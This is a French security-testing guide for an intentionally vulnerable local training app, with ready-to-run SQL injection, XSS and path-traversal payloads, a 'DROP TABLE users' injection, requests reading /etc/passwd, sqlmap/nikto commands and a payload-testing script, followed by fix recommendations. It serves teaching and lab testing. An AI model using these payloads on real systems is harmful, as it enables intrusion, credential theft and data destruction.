# Archive Platform - Tests de Sécurité

Ce fichier contient des exemples de tests pour identifier et exploiter les vulnérabilités intentionnelles.

## ⚠️ IMPORTANT
**Ces tests sont à des fins éducatives uniquement. Ne les utilisez que sur cette application de test.**

## 1. Test d'Injection SQL

### Test de Connexion
```bash
# Test 1: Contournement d'authentification
curl -X POST http://localhost:5000/login \
  -d "username=admin' OR '1'='1' --&password=anything" \
  -H "Content-Type: application/x-www-form-urlencoded"

# Test 2: Extraction de données
curl -X POST http://localhost:5000/login \
  -d "username=admin' UNION SELECT 1,username,password FROM users --&password=test" \
  -H "Content-Type: application/x-www-form-urlencoded"
```

### Test de Recherche
```bash
# Test d'injection dans la recherche
curl "http://localhost:5000/search?q=' UNION SELECT 1,2,3,4,5,6 --"
```

## 2. Test de Cross-Site Scripting (XSS)

### Dans le nom de dossier
1. Se connecter avec le compte test (admin/test123)
2. Créer un dossier avec le nom:
```html
<script>alert('XSS Vulnérabilité détectée!')</script>
```

### Dans l'upload de fichier
1. Créer un fichier avec un nom malveillant:
```html
<img src=x onerror=alert('XSS')>.txt
```

## 3. Test de Path Traversal

### Upload de fichier malveillant
1. Tenter d'uploader un fichier nommé:
```
../../../etc/passwd
```

2. Ou essayer:
```
..\..\..\windows\system32\drivers\etc\hosts
```

### Téléchargement de fichiers
```bash
# Tenter d'accéder à des fichiers système
curl "http://localhost:5000/download/../app.py"
curl "http://localhost:5000/download/../config.py"
curl "http://localhost:5000/download/../../etc/passwd"
```

## 4. Analyse des Secrets Hardcodés

### Fichiers à examiner
- `app.py` : Ligne 10-12 (clés secrètes)
- `config.py` : Tout le fichier (multiples secrets)

### Secrets exposés
```python
# Dans app.py
app.secret_key = 'super_secret_key_123_hardcoded'
API_TOKEN = 'sk-1234567890abcdef'
DATABASE_PASSWORD = 'admin123'

# Dans config.py
API_KEYS = {
    'stripe': 'sk_test_1234567890abcdef1234567890abcdef',
    'aws': 'AKIA1234567890ABCDEF',
    'google': 'AIzaSyD1234567890abcdef1234567890abcdef',
}
```

## 5. Analyse des Dépendances

### Installation d'outils d'analyse
```bash
pip install safety bandit
```

### Tests de sécurité
```bash
# Vérifier les vulnérabilités des dépendances
safety check

# Analyse statique du code
bandit -r . -f json

# Recherche de secrets
grep -r "password\|secret\|key\|token" . --include="*.py"
```

## 6. Tests de Configuration

### Vérifier le mode debug
1. Provoquer une erreur intentionnelle
2. Observer les informations exposées dans la stack trace

### Accès aux endpoints de debug
```bash
# Essayer d'accéder aux infos de debug
curl "http://localhost:5000/debug"
curl "http://localhost:5000/console"
```

## 7. Outils Automatiques

### Scanner de vulnérabilités web
```bash
# Installer OWASP ZAP ou Nikto
sudo apt-get install nikto

# Scanner l'application
nikto -h http://localhost:5000
```

### Tests d'injection SQL automatisés
```bash
# Installer sqlmap
pip install sqlmap

# Tester l'injection SQL
sqlmap -u "http://localhost:5000/login" --data="username=test&password=test" --dbs
```

## 8. Exploitation Avancée

### Combinaison d'attaques
1. **SQL + XSS**: Injecter du code JavaScript via SQL
2. **Path Traversal + Info Disclosure**: Lire les fichiers de configuration
3. **Secret Exposure + Privilege Escalation**: Utiliser les clés API exposées

### Scripts Python personnalisés
```python
#!/usr/bin/env python3
import requests

# Test automatique d'injection SQL
def test_sql_injection():
    payloads = [
        "admin' OR '1'='1' --",
        "admin' UNION SELECT 1,2,3 --",
        "'; DROP TABLE users; --"
    ]
    
    for payload in payloads:
        data = {'username': payload, 'password': 'test'}
        response = requests.post('http://localhost:5000/login', data=data)
        print(f"Payload: {payload}")
        print(f"Status: {response.status_code}")
        print("---")

if __name__ == "__main__":
    test_sql_injection()
```

## 9. Rapport de Vulnérabilités

Après les tests, documentez :

1. **Vulnérabilités identifiées**
2. **Méthodes d'exploitation**
3. **Impact potentiel**
4. **Recommandations de correction**
5. **Preuves de concept (PoC)**

## 10. Corrections Suggérées

Pour chaque vulnérabilité, implémentez les corrections et retestez :

- Requêtes paramétrées pour SQL
- Validation et échappement pour XSS
- `secure_filename()` pour Path Traversal
- Variables d'environnement pour les secrets
- Mise à jour des dépendances
- Désactivation du mode debug

---

**🎯 Objectif**: Comprendre, identifier et corriger les vulnérabilités de sécurité courantes dans les applications web.